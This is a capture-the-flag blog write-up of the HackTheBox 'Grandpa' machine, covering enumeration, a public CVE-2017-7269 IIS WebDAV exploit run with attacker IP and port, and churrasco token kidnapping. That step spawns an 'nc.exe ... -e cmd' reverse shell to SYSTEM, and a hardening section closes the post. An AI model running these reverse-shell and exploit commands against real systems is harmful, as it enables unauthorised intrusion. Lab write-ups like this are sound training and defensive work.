---
layout: post
title: HTB Grandpa WriteUp
date: 2026-12-28
categories:
- HackTheBox
- HackTheBox-Windows
tags:
- Windows-Server-2003
- IIS-6.0
- WebDAV
- CVE-2017-7269
- Buffer-Overflow
- Remote-Code-Execution
- SeImpersonatePrivilege
- Token-Kidnapping
- Churrasco
- MS09-012
- SMB-Transfer
- Privilege-Escalation
- Blue-Team
media_subpath: /assets/img/Grandpa
---
![Desktop View](Grandpa.png){: w="400"  h="400" }

# Grandpa Skills

**Grandpa CTF** is an Easy Windows machine where we will use the following skills:

- **Web Service & HTTP Methods Enumeration (`IIS 6.0`, `WebDAV`)**
- **Exploiting IIS 6.0 WebDAV `ScStoragePathFromUrl` Buffer Overflow (`CVE-2017-7269`)**
- **Windows Post-Exploitation & Privilege Enumeration (`systeminfo`, `whoami /priv`)**
- **SMB File Transfer via `impacket-smbserver`**
- **Privilege Escalation via `SeImpersonatePrivilege` / Token Kidnapping (`churrasco.exe` / `MS09-012`)**
- **IIS 6.0 WebDAV Hardening & Legacy EOL Risk Mitigation (Blue Team)**
- **Incident Response Cleanup & Perimeter Egress Filtering (Blue Team)**

---
## IP Address Enumeration

Using the usual `nmap` scan I've discovered port **80**:

```perl
❯ nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.8.29 -oG allPorts
Nmap scan report for 10.129.8.29
Host is up, received user-set (0.0062s latency).
Scanned at 2026-12-27 22:40:42 CET for 26s
Not shown: 65534 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack ttl 127
```

Then I launched a basic group of scripts to seek more info from the open port:

```java
❯ nmap -sCV -p80 10.129.8.29 -oN targeted
Nmap scan report for 10.129.8.29
Host is up (0.0059s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 6.0
|_http-title: Under Construction
|_http-server-header: Microsoft-IIS/6.0
| http-webdav-scan: 
|   Server Type: Microsoft-IIS/6.0
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, COPY, PROPFIND, SEARCH, LOCK, UNLOCK
|   Server Date: Sun, 27 Dec 2026 21:42:35 GMT
|   WebDAV type: Unknown
|_  Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
| http-methods: 
|_  Potentially risky methods: TRACE COPY PROPFIND SEARCH LOCK UNLOCK DELETE PUT MOVE MKCOL PROPPATCH
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

So we have to check the following port & service:

- **Port 80 -->  Microsoft IIS httpd 6.0**

Let's see what we can find on port 80

---
## Port 80 Enumeration & Exploitation

Let's run `whatweb` to check some headers and important info:

```bash
❯ whatweb http://10.129.8.29
http://10.129.8.29 [200 OK] Country[RESERVED][ZZ], HTTPServer[Microsoft-IIS/6.0], IP[10.129.8.29], Microsoft-IIS[6.0][Under Construction], MicrosoftOfficeWebServer[5.0_Pub], UncommonHeaders[microsoftofficewebserver], X-Powered-By[ASP.NET]
```
We are facing a pretty old version of **Microsoft IIS**, let's check it in the browser first.

![Desktop View](GrandpaMainPage.png)

Just a default **Under Construction** page, I tried **fuzzing a bit** but nothing was found.

I searched for **public exploits** using `searchsploit`

```bash
❯ searchsploit IIS 6.0
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                                                                                                        |  Path
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Microsoft IIS 4.0/5.0/6.0 - Internal IP Address/Internal Network Name Disclosure                                                                                                                                      | windows/remote/21057.txt
Microsoft IIS 5.0/6.0 FTP Server (Windows 2000) - Remote Stack Overflow                                                                                                                                               | windows/remote/9541.pl
Microsoft IIS 5.0/6.0 FTP Server - Stack Exhaustion Denial of Service                                                                                                                                                 | windows/dos/9587.txt
Microsoft IIS 6.0 - '/AUX / '.aspx' Remote Denial of Service                                                                                                                                                          | windows/dos/3965.pl
Microsoft IIS 6.0 - ASP Stack Overflow Stack Exhaustion (Denial of Service) (MS10-065)                                                                                                                                | windows/dos/15167.txt
Microsoft IIS 6.0 - WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow                                                                                                                                              | windows/remote/41738.py
Microsoft IIS 6.0 - WebDAV Remote Authentication Bypass                                                                                                                                                               | windows/remote/8765.php
Microsoft IIS 6.0 - WebDAV Remote Authentication Bypass (1)                                                                                                                                                           | windows/remote/8704.txt
Microsoft IIS 6.0 - WebDAV Remote Authentication Bypass (2)                                                                                                                                                           | windows/remote/8806.pl
Microsoft IIS 6.0 - WebDAV Remote Authentication Bypass (Patch)                                                                                                                                                       | windows/remote/8754.patch
Microsoft IIS 6.0/7.5 (+ PHP) - Multiple Vulnerabilities                                                                                                                                                              | windows/remote/19033.txt
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
```

A few **exploits** found, but the **WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow** is the most interesting one.

After analyzing the exploit and searching about it, this is what I found:

**CVE-2017-7269** is an unauthenticated stack-based buffer overflow in **IIS 6.0 WebDAV** (`httpext.dll`). A single crafted `PROPFIND` request gives you RCE.

The bug sits in `ScStoragePathFromUrl`, which parses the HTTP `If:` header and copies the URL into a fixed-size stack buffer without proper bounds checking. Sending `<http://` followed by a massive string overflows the stack.

Because IIS converts the input to **UTF-16** (inserting null bytes) and enforces URL bad-char limits, exploits like *explodingcan* use a two-stage payload:

- **Stage 1 (`If:` header) -->** Two oversized URLs corrupt the stack and hijack execution using Unicode-compatible gadgets.
- **Stage 2 (`PROPFIND` body) -->** Holds the raw shellcode cleanly. Stage 1 finds it in memory and jumps to it.

I found an exploit written by [geniuszly](https://github.com/geniuszly): [https://github.com/geniuszly/CVE-2017-7269](https://github.com/geniuszly/CVE-2017-7269)

1. Download the **script** using `wget` and grant **execution permissions**

```bash
❯ wget https://raw.githubusercontent.com/geniuszly/CVE-2017-7269/refs/heads/main/GenWebDavIISExploit.py
--2026-12-28 00:54:07--  https://raw.githubusercontent.com/geniuszly/CVE-2017-7269/refs/heads/main/GenWebDavIISExploit.py
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 2606:50c0:8000::154, 2606:50c0:8003::154, 2606:50c0:8001::154, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|2606:50c0:8000::154|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 15989 (16K) [text/plain]
Saving to: ‘GenWebDavIISExploit.py’

GenWebDavIISExploit.py                                        100%[=================================================================================================================================================>]  15,61K  --.-KB/s    in 0s      

2026-12-28 00:54:07 (82,6 MB/s) - ‘GenWebDavIISExploit.py’ saved [15989/15989]

❯ chmod +x GenWebDavIISExploit.py
```

2. Set a listener using `rlwrap nc`

```bash
❯ rlwrap nc -nvlp 4444
Listening on 0.0.0.0 4444
```

3. Execute `GenWebDavIISExploit.py`

- **ARGVs** -> RHOST - RPORT - LHOST - LPORT

```bash
❯ python3 GenWebDavIISExploit.py 10.129.8.29 80 10.10.16.81 4444
[*] Подключение к цели 10.129.8.29 на порту 80...
[*] Отправка специально сформированного HTTP-запроса для эксплуатации уязвимости...
[*] Длина полезной нагрузки: 1744 байт
[*] Ожидание обратного соединения...
```

> The script prints its status output in Russian: **connecting, sending the 1744-byte payload, and waiting for the callback**.
{: .prompt-info }

4. Wait for the **shell**

```bash
❯ rlwrap nc -nvlp 4444
Listening on 0.0.0.0 4444
Connection received on 10.129.8.29 1055
Microsoft Windows [Version 5.2.3790]
(C) Copyright 1985-2003 Microsoft Corp.

c:\windows\system32\inetsrv>
```

We gained a **reverse shell** as `nt authority\network service`.

## Shell as `nt authority\network service`

### Privilege Escalation

Running `systeminfo` we can see that we are facing a **Microsoft Windows Server 2003**

```bash
c:\windows\system32\inetsrv>systeminfo
systeminfo

Host Name:                 GRANPA
OS Name:                   Microsoft(R) Windows(R) Server 2003, Standard Edition
OS Version:                5.2.3790 Service Pack 2 Build 3790
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:             Uniprocessor Free
Registered Owner:          HTB
Registered Organization:   HTB
Product ID:                69712-296-0024942-44782
Original Install Date:     4/12/2017, 5:07:40 PM
System Up Time:            0 Days, 2 Hours, 33 Minutes, 47 Seconds
System Manufacturer:       VMware, Inc.
System Model:              VMware Virtual Platform
System Type:               X86-based PC
Processor(s):              1 Processor(s) Installed.
                           [01]: x86 Family 25 Model 1 Stepping 1 AuthenticAMD ~2595 Mhz
BIOS Version:              INTEL  - 6040000
Windows Directory:         C:\WINDOWS
System Directory:          C:\WINDOWS\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (GMT+02:00) Athens, Beirut, Istanbul, Minsk
Total Physical Memory:     1,023 MB
Available Physical Memory: 759 MB
Page File: Max Size:       2,470 MB
Page File: Available:      2,301 MB
Page File: In Use:         169 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    HTB
Logon Server:              N/A
Hotfix(s):                 1 Hotfix(s) Installed.
                           [01]: Q147222
Network Card(s):           N/A
```

In `NETWORK SERVICE` and **service accounts** in general, usually `SeImpersonatePrivilege` is enabled by default. On an unpatched **Windows Server 2003** this can be abused via **Token Kidnapping** (`MS09-012`) to steal a `SYSTEM` token.

```bash
c:\windows\system32\inetsrv>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAuditPrivilege              Generate security audits                  Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

#### Exploiting `SeImpersonatePrivilege` using `JuicyPotato.exe` (Failed)

At first I tried the classic `JuicyPotato.exe`

1. Download `JuicyPotato.exe` from [https://github.com/ohpe/juicy-potato/releases](https://github.com/ohpe/juicy-potato/releases)

2. Open an **SMB server** using `impacket-smbserver`

```bash
❯ impacket-smbserver smbFolder $(pwd)
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Config file parsed
[*] Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
[*] Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
[*] Config file parsed
[*] Config file parsed
```

3. Change directory to `C:\Windows\Temp` in the **target machine**

```bash
c:\windows\system32\inetsrv>cd C:\Windows\Temp

C:\WINDOWS\Temp>
```

4. Transfer the **binary** to the **target machine**

```bash
C:\WINDOWS\Temp>copy \\10.10.16.81\smbFolder\JuicyPotato.exe JuicyPotato.exe
copy \\10.10.16.81\smbFolder\JuicyPotato.exe JuicyPotato.exe
        1 file(s) copied.
```

5. Execute `JuicyPotato.exe` in the **target machine**

```bash
C:\WINDOWS\Temp>.\JuicyPotato.exe

The image file C:\WINDOWS\Temp\JuicyPotato.exe is valid, but is for a machine type other than the current machine.
```

First, the binary fails with a **machine-type mismatch** because this Server 2003 instance is 32-bit (`x86`) and the prebuilt `JuicyPotato.exe` is `x64`. On top of that, **JuicyPotato** doesn't support Windows Server 2003 due to missing modern DCOM/CLSID behavior, so we need a legacy alternative.

#### Exploiting `SeImpersonatePrivilege` using `churrasco.exe`

After some extensive research, I found an alternative exploit named `churrasco.exe` (pretty funny name for a Spanish speaker) that works on older systems.

Let's see how to use it:

1. Download `churrasco.exe` from [https://github.com/Re4son/Churrasco/raw/master/churrasco.exe](https://github.com/Re4son/Churrasco/raw/master/churrasco.exe)

2. Open an **SMB server** using `impacket-smbserver`

```bash
❯ impacket-smbserver smbFolder $(pwd)
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Config file parsed
[*] Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
[*] Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
[*] Config file parsed
[*] Config file parsed
```

3. Transfer `churrasco.exe` and `nc.exe` to the **target machine**

```bash
C:\WINDOWS\Temp>copy \\10.10.16.81\smbFolder\churrasco.exe churrasco.exe
copy \\10.10.16.81\smbFolder\churrasco.exe churrasco.exe
        1 file(s) copied.
        
C:\WINDOWS\Temp>copy \\10.10.16.81\smbFolder\nc.exe nc.exe
copy \\10.10.16.81\smbFolder\nc.exe nc.exe
        1 file(s) copied.
```

4. Open a listener using `rlwrap nc`

```bash
❯ rlwrap nc -nvlp 443
Listening on 0.0.0.0 443
```

5. Execute `churrasco.exe` along with a **reverse shell** payload in the **target machine**

```bash
C:\WINDOWS\Temp>.\churrasco.exe -d "C:\Windows\Temp\nc.exe 10.10.16.81 443 -e cmd"
.\churrasco.exe -d "C:\Windows\Temp\nc.exe 10.10.16.81 443 -e cmd"
/churrasco/-->Current User: NETWORK SERVICE 
/churrasco/-->Getting Rpcss PID ...
/churrasco/-->Found Rpcss PID: 668 
/churrasco/-->Searching for Rpcss threads ...
/churrasco/-->Found Thread: 672 
/churrasco/-->Thread not impersonating, looking for another thread...
/churrasco/-->Found Thread: 676 
/churrasco/-->Thread not impersonating, looking for another thread...
/churrasco/-->Found Thread: 684 
/churrasco/-->Thread impersonating, got NETWORK SERVICE Token: 0x730
/churrasco/-->Getting SYSTEM token from Rpcss Service...
/churrasco/-->Found NETWORK SERVICE Token
/churrasco/-->Found SYSTEM token 0x728
/churrasco/-->Running command with SYSTEM Token...
/churrasco/-->Done, command should have ran as SYSTEM!
```

6. Check the listener

```bash
❯ rlwrap nc -nvlp 443
Listening on 0.0.0.0 443
Connection received on 10.129.8.29 1068
Microsoft Windows [Version 5.2.3790]
(C) Copyright 1985-2003 Microsoft Corp.

C:\WINDOWS\TEMP>whoami

nt authority\system
```

***Pwned!***

We can now read both flags:

```bash
C:\DOCUME~1\Harry\Desktop>type user.txt
bdff5ec6******************a5d869


C:\DOCUME~1\Administrator\Desktop>type root.txt
9359e905******************28bb7b
```

---
## Remedying and Securing the Machine

In this section, we will clean up the artifacts left behind during privilege escalation and harden every attack vector exploited on **Grandpa**. Note that **Windows Server 2003** doesn't ship with PowerShell or `netsh advfirewall` by default, so all commands below use native `cmd.exe` utilities.

### 1. Incident Response: Removing Dropped Binaries

During our attempts to escalate privileges from `NETWORK SERVICE` to `SYSTEM`, we copied three executables into `C:\WINDOWS\Temp` over SMB: `JuicyPotato.exe`, `churrasco.exe`, and `nc.exe`. None of them should stay on disk.

1. Delete the dropped binaries from `C:\WINDOWS\Temp`:

```bash
C:\WINDOWS\Temp> del /F /Q C:\WINDOWS\Temp\JuicyPotato.exe C:\WINDOWS\Temp\churrasco.exe C:\WINDOWS\Temp\nc.exe
```

2. Confirm they are gone with `dir C:\WINDOWS\Temp`.

---

### 2. Mitigating `CVE-2017-7269` (Disabling WebDAV on IIS 6.0)

Our initial foothold came from an unauthenticated stack-based buffer overflow in **IIS 6.0 WebDAV** (`httpext.dll`), triggered via a crafted `PROPFIND` request.

**Why was it vulnerable?**

`ScStoragePathFromUrl` failed to perform proper bounds checking on the HTTP `If:` header before copying the URL into a fixed-size stack buffer. Because **Windows Server 2003** reached End-of-Life in July 2015, **Microsoft never released an official patch** for `CVE-2017-7269`.

**How to fix it:**

The only supported mitigation on IIS 6.0 is to disable **WebDAV** completely (which also removes risky methods like `PROPFIND`, `COPY`, `MOVE`, `LOCK`, and `UNLOCK`):

1. List Web Service Extensions to confirm `WebDAV` is allowed, then disable it using `iisext.vbs` and restart IIS:

```bash
C:\WINDOWS\system32> cscript iisext.vbs /ListExt
C:\WINDOWS\system32> cscript iisext.vbs /DisExt "WebDAV"
C:\WINDOWS\system32> iisreset
```

*(Alternatively, open **IIS Manager** → **Web Service Extensions** → select **WebDAV** → click **Prohibit**.)*

---

### 3. Mitigating `SeImpersonatePrivilege` / Token Kidnapping (`MS09-012`)

Once inside as `nt authority\network service`, we leveraged `SeImpersonatePrivilege` and `churrasco.exe` to impersonate the `SYSTEM` token from the `Rpcss` service.

**Why was it vulnerable?**

While `SeImpersonatePrivilege` is legitimately assigned to service accounts like `NETWORK SERVICE`, Windows Server 2003 SP2 (missing the `MS09-012` security update) suffers from the Token Kidnapping flaw, allowing low-privilege service processes holding that right to obtain `SYSTEM` tokens over local RPC/named pipes.

**How to fix it:**

1. **Apply `MS09-012` (legacy baseline):** In an isolated legacy environment that cannot be decommissioned immediately, install the `MS09-012` bulletin update to block the `Rpcss` token-impersonation path.
2. **Avoid stripping `SeImpersonatePrivilege` blindly:** Removing it from `NETWORK SERVICE` inside `secpol.msc` (*Local Policies → User Rights Assignment → Impersonate a client after authentication*) can break legitimate IIS and COM services, so patching and OS migration are far safer than breaking system defaults.
3. **Restrict outbound access & isolate services:** Keep IIS application pools isolated with minimal filesystem permissions (`C:\WINDOWS\Temp` write access and tool execution restricted where possible).

---

### 4. Firewall & Perimeter Egress Filtering

During exploitation, the server opened two outbound reverse shells (ports `4444` and `443`) and pulled binaries directly over outbound **SMB (TCP `445`)** from our attacker machine.

1. Enable Windows Server 2003's built-in firewall (note that on Server 2003 SP2 this is `netsh firewall`, not `netsh advfirewall`) to lock down inbound traffic:

```bash
C:\WINDOWS\system32> netsh firewall set opmode mode=ENABLE
C:\WINDOWS\system32> netsh firewall set allowedprogram C:\WINDOWS\system32\inetsrv\w3wp.exe "IIS" DISABLE
C:\WINDOWS\system32> netsh firewall set portopening TCP 80 "HTTP" ENABLE
```

2. **Enforce egress filtering at the network firewall (critical):** Server 2003's native firewall focuses primarily on inbound connections and lacks modern outbound rule management. Block outbound **SMB (`TCP 445`)** and arbitrary outbound high ports directly at your perimeter firewall or via **IPsec policies** (`secpol.msc`) so a compromised web server cannot fetch tools or open reverse shells.

> **Grandpa** runs **Windows Server 2003 Standard Edition SP2 (x86)**, which reached End-of-Life in **July 2015** and receives zero security updates (including no patch for `CVE-2017-7269`). In a real production environment, these controls are strictly temporary containment while migrating the workloads to a supported Windows Server release.
{: .prompt-warning }

---
## Final Thoughts

**Grandpa** is a classic legacy Windows box that shows how brutal unpatched infrastructure can get: a single exposed **IIS 6.0 WebDAV** service gives you an unauthenticated shell with zero credentials, and an outdated kernel/OS turns a standard service-account privilege into full `SYSTEM` access in seconds.

My favorite lesson here was hitting the wall with `JuicyPotato.exe`—checking the error reminded me to pay attention to OS architecture (`x86` vs `x64`) and legacy Windows internals before switching to `churrasco.exe` (`MS09-012`) to pull off Token Kidnapping cleanly.

From a Blue Team perspective, **Grandpa** is a textbook case of why End-of-Life systems are so dangerous: when Microsoft stops shipping patches for vulnerabilities like `CVE-2017-7269`, disabling unused modules like **WebDAV**, cleaning up artifacts, and enforcing strict outbound firewall rules (blocking egress SMB and reverse shells) are your only defense until you migrate off the box.

---

![Desktop View](GrandpaPwn.png)

---
**Thanks for reading! I'd appreciate it if you took a look at my other posts :)**

